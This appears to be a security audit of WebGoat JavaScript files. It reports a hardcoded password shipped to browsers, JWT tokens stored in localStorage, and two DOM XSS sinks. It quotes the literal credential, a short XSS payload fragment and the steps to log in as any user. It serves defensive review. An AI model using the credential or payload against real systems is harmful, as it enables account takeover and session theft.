
## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded password in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is shipped to every browser inside the page's JavaScript, so it is effectively public — anyone can read it via "View Source" or the JS bundle. Because the username is a client-controlled parameter (`login(user)`), an attacker can extract this shared secret and authenticate as *any* user by POSTing to `JWT/refresh/login` with an arbitrary `user` value and the hardcoded password, obtaining that user's access and refresh tokens. Any reuse of this secret in other environments (e.g., as a default/shared credential) further amplifies the impact.

### [LOW] JWT access and refresh tokens persisted in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are stored in `localStorage`, which is readable by any same-origin JavaScript. Any XSS flaw or compromised third-party script on the page can exfiltrate both tokens; the refresh token then lets the attacker silently mint new access tokens via the `JWT/refresh/newToken` endpoint, maintaining persistent session hijack well beyond the access token's lifetime. Storing tokens in HttpOnly, Secure cookies would keep them out of reach of scripts.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS — unsanitized server feedback/output injected via `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)

},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: `data.feedback` and `data.output` from the assignment AJAX response (lines 120–121) are inserted into the DOM with `.html()`, which parses the string as HTML and executes embedded scripts. No sanitization is performed; worse, `removeSlashesFromJSON` (line 168, `str.replace(/\\(.)/g, "$1")`) actively strips backslash escapes, so any server-side escaping of the payload (e.g., `\"`, `\u003c`-style sequences) is undone before injection, re-activating escaped HTML. Any user-controlled data that the server echoes into an assignment's `output`/`feedback` (e.g., input stored in shared lesson state and later rendered to other users) becomes stored XSS: attacker-supplied markup such as `<img src=x onerror=...>` executes in the victim's authenticated session, allowing session/cookie theft and privileged actions. The same sink is also reached with raw error bodies via `onErrorResponse` (line 157: `this.renderFeedback(data.responseText)`), which injects the unfiltered `responseText` of 403 responses into the DOM.

### [LOW] DOM XSS sink in test helper `showTestParam`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: This public method on the view writes its argument directly into the page through `.html()` without any sanitization, making it a live DOM-XSS gadget. If it is ever invoked with attacker-influenced input (e.g., a value taken from the URL/route parameters by another module), arbitrary JavaScript executes in the user's session. It is not called within this file, which limits current exploitability, hence LOW severity — but the sink should be removed or switched to `.text()` since it is shipped in production code.
